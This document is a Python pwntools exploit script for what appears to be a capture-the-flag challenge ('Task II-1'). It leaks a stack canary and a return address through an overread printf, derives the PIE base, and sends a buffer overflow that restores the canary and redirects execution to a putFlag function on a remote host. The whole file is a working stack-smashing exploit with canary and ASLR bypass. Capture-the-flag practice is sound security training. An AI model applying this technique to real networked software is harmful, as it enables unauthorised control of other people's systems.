#!/usr/bin/env python3
"""
ret2flag exploit — Task II-1
Stack layout in try():
  buf        [rbp-0x20] : 16 bytes  (offset 0)
  gap        [rbp-0x10] :  8 bytes  (offset 16)
  canary     [rbp-0x08] :  8 bytes  (offset 24)  canary[0] = 0x00 always
  saved RBP  [rbp+0x00] :  8 bytes  (offset 32)
  ret addr   [rbp+0x08] :  8 bytes  (offset 40)

Leak strategy:
  Attempt 0: send 25 bytes (overwrite canary[0] with 'A') →
    printf prints past canary into saved_rbp — reveals canary[1..7].
    Real canary = b'\x00' + canary[1..7].
  Attempt 1: send 40 bytes (fill through saved_rbp) →
    printf reveals ret_addr[0..5].  bytes 6-7 = 0x00 (user-space addr).
    Reconstruct ret_addr = ret_bytes + b'\x00\x00'.
  Attempts 2-3: dummy sends.
  Attempt 4: overflow with correct canary + putFlag address.

putFlag PIE offset: 0x1269
ret-from-try offset in main: 0x1476 (instruction after `call try`)
"""

import sys
from pwn import *

PUTFLAG_OFFSET  = 0x1269
RET_FROM_TRY    = 0x1476   # main+?? : instruction after `call try`


def recv_line(io):
    """Receive one complete output line (printf output + puts newline)."""
    return io.recvuntil(b'\n')


def do_send_and_leak(io, payload):
    """Send payload, return raw response bytes (one full line)."""
    io.send(payload)
    line = recv_line(io)
    return line


def extract_stack_bytes(line, payload_len):
    """
    Given a response line like b'Your password is <payload><stack_bytes>Password is...\n',
    extract the bytes immediately after our payload up to 'Password is '.
    """
    marker = b'Your password is '
    idx = line.find(marker)
    if idx == -1:
        return b''
    after_marker = line[idx + len(marker):]
    # Everything after payload is stack leak until 'Password is '
    end = after_marker.find(b'Password is ')
    stack_section = after_marker[:end] if end >= 0 else after_marker
    # The first payload_len bytes are our own input
    return stack_section[payload_len:]


def main():
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <host> <port>")
        sys.exit(1)

    host = sys.argv[1]
    port = int(sys.argv[2])

    context.arch = 'amd64'
    context.log_level = 'warning'

    io = remote(host, port)
    io.recvline()  # banner: "Here is another password checker..."

    # ── Attempt 0: leak canary bytes 1-7 (+ saved_rbp) ──────────────────────
    # Send 25 bytes: fills buf(16) + gap(8) + canary[0] → printf reads past
    # canary[0]=0x00 (overwritten with 'A'), revealing canary[1..7] + saved_rbp
    line0 = do_send_and_leak(io, b'A' * 25)
    leak0 = extract_stack_bytes(line0, 25)
    log.debug(f"Attempt 0 raw leak ({len(leak0)}): {leak0.hex()}")

    # canary[1..7] are the first 7 bytes of leak0
    canary_high = leak0[:7]          # bytes 1-7 of canary
    real_canary = b'\x00' + canary_high  # byte 0 is always 0x00
    canary_val = u64(real_canary)
    log.info(f"Canary: {hex(canary_val)}")

    # ── Attempt 1: leak ret_addr bytes 0-5 ───────────────────────────────────
    # Send 40 bytes: fills buf(16)+gap(8)+canary(8)+saved_rbp(8)
    # printf reveals ret_addr until its null bytes (bytes 6-7 = 0x00)
    line1 = do_send_and_leak(io, b'A' * 40)
    leak1 = extract_stack_bytes(line1, 40)
    log.debug(f"Attempt 1 raw leak ({len(leak1)}): {leak1.hex()}")

    # ret_addr bytes 0-5 are leak1[0:6]; bytes 6-7 = 0x00
    ret_bytes = leak1[:6]
    ret_addr_val = u64(ret_bytes + b'\x00\x00')
    log.info(f"Ret addr: {hex(ret_addr_val)}")

    pie_base = ret_addr_val - RET_FROM_TRY
    putflag_addr = pie_base + PUTFLAG_OFFSET
    log.info(f"PIE base:  {hex(pie_base)}")
    log.info(f"putFlag:   {hex(putflag_addr)}")

    if pie_base & 0xfff != 0:
        log.warning(f"PIE base not page-aligned: {hex(pie_base)} — check RET_FROM_TRY offset")

    # ── Attempts 2-3: burn remaining non-exploit attempts ────────────────────
    for _ in range(2):
        do_send_and_leak(io, b'X')

    # ── Attempt 4: exploit ───────────────────────────────────────────────────
    # Payload layout:
    #   buf(16)        : 16 bytes of padding
    #   gap(8)         :  8 bytes of padding
    #   canary(8)      : real canary value (restored)
    #   saved_rbp(8)   : any value (we need ret to work, rbp doesn't matter much)
    #   ret_addr(8)    : putFlag address
    saved_rbp_bytes = leak0[7:15] if len(leak0) >= 15 else b'\x00' * 8
    # Pad saved_rbp to 8 bytes (it may have trailing 0x00 bytes not captured)
    saved_rbp_bytes = saved_rbp_bytes.ljust(8, b'\x00')

    payload  = b'A' * 16          # buf
    payload += b'B' * 8           # gap
    payload += p64(canary_val)    # restored canary
    payload += saved_rbp_bytes    # saved RBP (restored to avoid issues)
    payload += p64(putflag_addr)  # return address → putFlag

    io.send(payload)

    # putFlag calls puts(flag) which writes the flag + newline
    output = io.recvall(timeout=5)
    # Filter to just the flag line
    lines = output.decode(errors='replace').splitlines()
    for line in lines:
        if 'FLAG' in line or 'CSC' in line:
            print(line)
            break
    else:
        # Print everything if flag pattern not found
        print(output.decode(errors='replace'))

    io.close()


if __name__ == '__main__':
    main()
